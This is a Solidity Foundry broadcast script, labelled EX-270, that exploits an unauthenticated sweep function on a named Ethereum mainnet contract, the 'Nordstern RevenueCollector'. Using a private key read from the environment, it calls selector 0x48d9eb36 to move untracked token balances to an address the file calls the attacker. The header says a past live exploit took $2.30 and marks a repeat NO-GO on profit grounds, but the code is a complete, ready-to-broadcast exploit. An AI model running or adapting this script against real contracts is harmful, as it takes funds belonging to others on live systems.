// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

// EX-270 — Nordstern RevenueCollector unauthenticated incoming-token sweep (Ethereum, chain id 1).
// VERDICT: NO-GO (live liquid unaccounted ~$0.106 marks / ~$0.057 STRCx exit proceeds; gas ~$0.019;
// max net ~$0.038; historic one-off live exploit $2.30 at block 26659371 not repeatable).
// Guarded broadcast script: sweeps one configured ERC-20 token's unaccounted incoming balance
// (actual - tracked) to the attacker EOA via selector 0x48d9eb36. Reads PRIVATE_KEY/TOKEN from env;
// requires CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX270; never prints keys.

interface Vm {
    function envUint(string calldata name) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function envAddress(string calldata name) external view returns (address);
    function addr(uint256 privateKey) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

interface IRevenueCollector {
    function balances(address token) external view returns (uint256);
}

contract Ex270Sweep {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant CHAIN_ID = 1;
    address constant COLLECTOR = 0x28BF6006d87De7F44445905Aa4f5CB8C0D8cbA02;
    address constant DEFAULT_TOKEN = 0x1Aad217B8F78dbA5E6693460e8470F8b1A3977f3; // STRCx (highest liquid unaccounted)
    bytes4 constant SWEEP_INCOMING_SELECTOR = 0x48d9eb36;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function run() external {
        require(block.chainid == CHAIN_ID, "EX270: wrong chain id");
        require(
            keccak256(bytes(vm.envString("CONFIRM_BROADCAST"))) == keccak256("YES_I_UNDERSTAND_EX270"),
            "EX270: missing CONFIRM_BROADCAST sentinel"
        );
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        address token = DEFAULT_TOKEN;
        // Optional TOKEN env override; default STRCx.
        string memory tokenStr = vm.envString("TOKEN");
        if (bytes(tokenStr).length != 0 && keccak256(bytes(tokenStr)) != keccak256(bytes(""))) {
            token = vm.envAddress("TOKEN");
        }
        uint256 actual = IERC20(token).balanceOf(COLLECTOR);
        uint256 tracked = IRevenueCollector(COLLECTOR).balances(token);
        require(actual > tracked, "EX270: no incoming tokens");
        uint256 incoming = actual - tracked;
        require(COLLECTOR.code.length == 2650, "EX270: collector code size changed");

        vm.startBroadcast(pk);
        (bool ok, ) = COLLECTOR.call(
            abi.encodeWithSelector(SWEEP_INCOMING_SELECTOR, token, incoming, attacker, false)
        );
        require(ok, "EX270: sweep call failed");
        vm.stopBroadcast();

        require(IERC20(token).balanceOf(COLLECTOR) == tracked, "EX270: principal not preserved");
        require(IRevenueCollector(COLLECTOR).balances(token) == tracked, "EX270: tracked balance changed");
        emit log_named_address("attacker", attacker);
        emit log_named_address("token", token);
        emit log_named_uint("incoming_swept_raw", incoming);
    }
}
